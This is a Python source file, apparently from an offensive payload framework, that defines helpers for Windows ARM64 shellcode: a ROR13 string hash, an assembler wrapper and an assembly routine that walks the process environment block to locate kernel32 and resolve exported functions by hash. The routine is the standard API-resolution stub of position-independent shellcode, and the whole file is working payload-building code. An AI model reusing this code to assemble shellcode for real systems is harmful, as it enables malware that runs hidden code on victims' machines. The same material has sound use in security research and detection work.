from libs.terasm.api import CPU, Assembler


class WindowsAarch64:
    """Shared helpers for Windows ARCH_AArch64 payloads."""

    def ror13_hash(self, value: str) -> int:
        """Calculate a 32-bit ROR13 hash."""
        h = 0

        for b in value.encode():
            h = ((h >> 13) | (h << 19)) & 0xFFFFFFFF
            h = (h + b) & 0xFFFFFFFF

        return h

    def compile_aarch64(self, asm_string: str) -> bytes:
        """Compile AArch64 assembly into raw bytes."""
        result = Assembler.assemble(CPU.arm64(), self.without_inline_comments(asm_string), addr=0x1000)
        return result.data

    def without_inline_comments(self, string: str) -> str:
        """Remove inline comments and empty lines."""
        return "\n".join(line.split("//", 1)[0].strip() for line in string.splitlines() if line.split("//", 1)[0].strip())

    def asm_block_api_aarch64(self):
        """Generate asm block api for windows aarch64."""
        return """
        find_kernel32:
            ldr     x6, [x18, #0x60]
            ldr     x6, [x6,  #0x18]
            ldr     x6, [x6,  #0x30]
        next_module:
            ldr     x3, [x6, #0x10]
            ldr     x7, [x6, #0x40]
            ldr     x6, [x6]
            ldrh    w8, [x7, #24]
            cbnz    w8, next_module
        find_function_shorten:
            b       find_function_shorten_bnc
        find_function_ret:
            str     x30, [x29, #0x08]
            b       resolve_symbols_kernel32
        find_function_shorten_bnc:
            bl      find_function_ret
        find_function:
            mov     w10, w0
            ldr     w8,  [x3, #0x3c]
            add     x8,  x8, x3
            ldr     w9,  [x8, #0x88]
            add     x9,  x9, x3
            ldr     w4,  [x9, #0x18]
            ldr     w11, [x9, #0x20]
            add     x11, x11, x3
        find_function_loop:
            cbz     w4, find_function_finished
            sub     w4, w4, #1
            mov     w15, w4
            lsl     x15, x15, #2
            add     x15, x11, x15
            ldr     w12, [x15]
            add     x6,  x12, x3
        compute_hash:
            mov     w5, wzr
        compute_hash_again:
            ldrb    w0, [x6], #1
            cbz     w0, compute_hash_finished
            ror     w5, w5, #13
            add     w5, w5, w0
            b       compute_hash_again
        compute_hash_finished:
        find_function_compare:
            cmp     w5, w10
            b.ne    find_function_loop
            ldr     w12, [x9, #0x24]
            add     x12, x12, x3
            mov     w15, w4
            lsl     x15, x15, #1
            add     x15, x12, x15
            ldrh    w4,  [x15]
            ldr     w12, [x9, #0x1c]
            add     x12, x12, x3
            mov     w15, w4
            lsl     x15, x15, #2
            add     x15, x12, x15
            ldr     w13, [x15]
            add     x0,  x13, x3
        find_function_finished:
            ret
        """
